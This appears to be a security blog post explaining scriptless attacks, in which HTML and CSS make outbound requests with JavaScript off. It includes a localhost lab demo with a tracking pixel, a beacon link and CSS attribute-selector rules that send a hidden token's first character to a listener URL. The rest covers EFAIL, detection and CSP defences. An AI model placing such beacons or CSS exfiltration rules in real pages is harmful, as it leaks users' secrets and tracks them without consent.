---
title: Zero Script -  Full Leak
date: 2026-11-26
tags: [red-team, phishing, css, detection]
---

![image](../assets/zero_script_thumbnail.png)

# Zero Script - What a Page Still Leaks With JavaScript Off

> TL;DR - "No JavaScript" is not the same as "no risk". A plain HTML page, with not a single line of script, can still make your browser reach out to a server I control the moment you open it or tap a link. That one request is the whole trick. Stretch it a little with CSS and the page can leak the actual contents of a form, one character at a time. This is the idea behind scriptless attacks (Heiderich et al., 2012), the EFAIL email break in 2018, and a fresh round of CSS webmail attacks in 2026. I build the simplest version in a lab, show where it bites in real world, then show how to shut it down.

### Why This Matters
A lot of defences quietly assume the same thing. Block the JavaScript and the page is safe. NoScript, a strict script policy, an email client that strips scripts, a file preview that never runs code. All of them lean on that one idea.
 
I ran into the gap by accident. I was building my gym workout plan as a single HTML file that had to open in the iPhone's **Quick Look** preview. Quick Look does not run JavaScript, so none of my script worked. Fine. I rebuilt the interactive bits with pure HTML and CSS and it worked instantly. However that got me thinking. If the preview happily renders my links, my images and my styles, what else will it fetch without asking me? The answer is quite a lot, and every fetch goes somewhere.
 
Thats the point of this post. **The browser, not the script, does the talking.** Turning off JavaScript closes one door and leaves several others wide open.

### Part 1 - The One Idea
Here is the whole technique in one sentence. **HTML tells the browser to go and fetch things, and fetching is a request you can watch.**

When a page loads, the browser does not wait for a script. It reads the markup and starts pulling in whatever the markup points at. Images, stylesheets, fonts, preloads, background images in CSS. Each one is an HTTP request to wherever the URL says. If that URL is a server I own, I see the request land. No script ran. Nothing was "executed" in the way people usually mean. The browser just did its job.

So there are two flavours straight away.
- **Zero-click** - things the browser fetches on its own, like an `<img>`. Opening the page is enough.
- **One-click** - things that fire when you act, like an `<a>` link you tap.
The cure53 project **HTTPLeaks** keeps a running catalogue of every HTML and CSS feature that can make an outbound request. It is a long list, and none of it needs JavaScript.

### Part 2 - The Simplest Demo
Everything below runs on my own laptop, pointing at my own listener. No target but me.
**1. Stand up something that logs requests.** The shortest version needs nothing installed. Python's built-in server prints every request, full path and query string included, straight to the terminal.
```bash
# in an empty folder - this is the "attacker" listener
python3 -m http.server 8000
```

**2. Write a page with no script in it at all.** One auto-loading image, one ordinary link.
```html
<!doctype html>
<html>
<head><meta charset="utf-8"><title>Just an ordinary page</title></head>
<body>
  <h1>Nothing to see here</h1>

  <!-- zero-click: fetched the instant the page renders -->
  <img src="http://127.0.0.1:8000/pixel.png?event=opened" width="1" height="1" alt="">

  <!-- one-click: fires only when the link is tapped -->
  <p><a href="http://127.0.0.1:8000/go?event=link_tapped">Read more</a></p>
</body>
</html>
```

**3. Open it and watch the terminal.** The image line lands the moment the page renders. The link line lands when I tap it.
![Figure 1](../assets/fig_1_listener_records.png)
*Figure 1: GET /pixel.png?event=opened on open, and GET /go?event=link_tapped after the tap.*

The terminal shows the browser reached out twice without a line of JavaScript. What it does not show is any clever exploit. There isnt one. This is just how the web works, which is exactly why it is easy to miss.
The "opened" hit is how email tracking pixels have worked for twenty years. The "link_tapped" hit is how any phishing link reports a click. Neither needs script, so stripping script does not stop them.

### Part 3 - Smuggling Data Out With CSS
A beacon only tells me that something happened. The clever step is making the page leak what it contains, still with no script. CSS is enough.

CSS attribute selectors can match an element by the value of one of its attributes, and a matched rule can load a background image. Chain those two facts together. Imagine a page with a hidden token and a stylesheet I control.
```html
<input name="token" value="s3cr3t">

<style>
  input[name="token"][value^="a"] { background: url("http://127.0.0.1:8000/leak?c=a") }
  input[name="token"][value^="b"] { background: url("http://127.0.0.1:8000/leak?c=b") }
  /* ... one rule for every character ... */
  input[name="token"][value^="s"] { background: url("http://127.0.0.1:8000/leak?c=s") }
</style>
```
Only the rule whose letter matches the start of the value fires, so only that one background loads. My listener receives `GET /leak?c=s` and I have learned the first character.
![Figure 2](../assets/fig_2_css_leak.png)
*Figure 2: A single GET /leak?c=s arrives, and nothing for the other letters.*

The one request tells me the value starts with "s". What it does not do is leak the rest, not on its own. For that you repeat the trick on the next character. PortSwigger's **Blind CSS Exfiltration** research automates the whole value using `@import` chaining and the newer `:has()` selector, pulling out entire hidden fields character by character. The principle is the same as this toy. A selector matches, a background loads, the request carries the secret. I am keeping the lab to the first character on purpose, because the point here is the mechanism and not a ready-made tool.

### Part 4 - Where This Bites in the Real World
This is not a party trick. The same idea shows up across fifteen years of real research and real attacks.

| Year | What it was | The scriptless part |
| --- | --- | --- |
| **2012** | **Scriptless Attacks** (Heiderich et al.) | The paper that named the class. CSS, plain HTML, SVG and fonts can exfiltrate data from a well-protected page with no JavaScript at all. |
| **2018** | **EFAIL** | An unclosed `<img>` tag smuggled into an encrypted email made clients like Apple Mail and Thunderbird send the decrypted plaintext to an attacker URL when remote content loaded. |
| **ongoing** | **Tracking pixels** | A 1x1 `<img>` in a marketing email that reports back the instant you open it. Scriptless surveillance, in production, everywhere. |
| **2026** | **CSS webmail attacks** | Fresh research showed CSS smuggled into an email can break out of the message body and leak data inside Gmail, Outlook and Proton Mail webmail. Still CSS, still no script. |

The common thread is this. Each one lives in a place where scripts are supposed to be blocked already, an encrypted email, a webmail reading pane, a file preview. The defence assumed "no script" was the finish line. It was not.

Also it maps straight back to my gym-page problem. A file preview that refuses to run JavaScript will still happily fetch a remote image. A convincing HTML attachment that renders in an email preview pane can beacon out and show working links before the victim clicks anything.

### Part 5 - How to Spot It
There is no single alert that says "scriptless exfiltration". You watch for the shape of it. **Content you are rendering making outbound requests you did not expect.**

- **Outbound requests from a document that should be inert.** An email, a preview, a report fetching remote images, fonts or stylesheets from a domain you dont recognise.
- **Lots of short requests with single-character or incrementing query values** from the same source in a burst. That is the fingerprint of CSS attribute-selector exfiltration walking a secret one letter at a time.
- **URLs carrying odd payloads.** Unclosed tags, long encoded blobs, values that look like leaked form data rather than a filename.
If you run a mail gateway or a proxy, the single most useful control is also a detection point. **Log and strip remote content.** Anything that still tries to call out after stripping is worth a look.

### Part 6 - How to Shut It Down
##### 1. Stop treating "no JavaScript" as the control
It never was. The control is what the page is allowed to fetch, not whether it can run code.

##### 2. Content Security Policy
For anything you host, CSP decides which origins the browser may load resources from. Lock down where images, styles, fonts and connections can go, and the beacon has nowhere to land.
```
Content-Security-Policy: default-src 'self'; img-src 'self'; style-src 'self'; font-src 'self'; connect-src 'self'
```
For CSS injection specifically, use a **nonce** on `style-src` so attacker-supplied styles never apply in the first place. CSP does not fix everything, the PortSwigger work shows ways around weak policies, but a tight `img-src`, `style-src` and `connect-src` closes the easy paths.

##### 3. Block remote content in anything that renders untrusted HTML
This is the EFAIL lesson, still true. In mail clients, turn off automatic loading of remote images and styles. For a gateway, strip or proxy remote content so nothing calls out on open.

##### 4. Harden the previews
File previews and reading panes are the soft targets because people trust them. Treat an HTML attachment as untrusted content and not a harmless document. For high-risk browsing, Tor Browser's **Safest** mode plus a strict CSP go further than NoScript alone, because they cut the fetch and not just the script.

##### Key Takeaways
- **The browser does the talking, not the script.** HTML and CSS make requests on their own, so "no JavaScript" blocks one path and leaves the rest open.
- **A single request is the whole attack.** Open-tracking and click-tracking need no code, just an `<img>` and an `<a>`.
- **CSS can leak the actual data**, one character at a time, through attribute selectors and background URLs.
- **This is a named, repeating pattern.** Scriptless Attacks (2012), EFAIL (2018), CSS webmail attacks (2026), not a novelty.
- **Control the fetch, not the script.** CSP, blocked remote content and hardened previews are what actually close it.

### References
01. cure53 - [HTTPLeaks: a catalogue of ways HTML makes requests](https://github.com/cure53/HTTPLeaks)
02. Heiderich, Niemietz, Schuster, Holz, Schwenk - [Scriptless Attacks: Stealing the Pie Without Touching the Sill (CCS 2012)](https://www.nds.rub.de/research/publications/scriptless-attacks)
03. PortSwigger Web Security Academy - [Dangling markup injection](https://portswigger.net/web-security/cross-site-scripting/dangling-markup)
04. Gareth Heyes, PortSwigger - [Blind CSS Exfiltration: exfiltrate unknown web pages](https://portswigger.net/research/blind-css-exfiltration)
05. Poddebniak et al. - [EFAIL: Breaking S/MIME and OpenPGP Email Encryption using Exfiltration Channels](https://efail.de/)
06. OWASP - [Content Security Policy Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)
07. MDN - [The details disclosure element](https://developer.mozilla.org/en-US/docs/Web/HTML/Element/details)

##### A supporter is worth a thousand followers! [Buy Me a Coffee](https://www.buymeacoffee.com/dx73r). If you like this blog, follow me on [GitHub](https://github.com/dx7er) and [LinkedIn](https://www.linkedin.com/in/dx73r/).
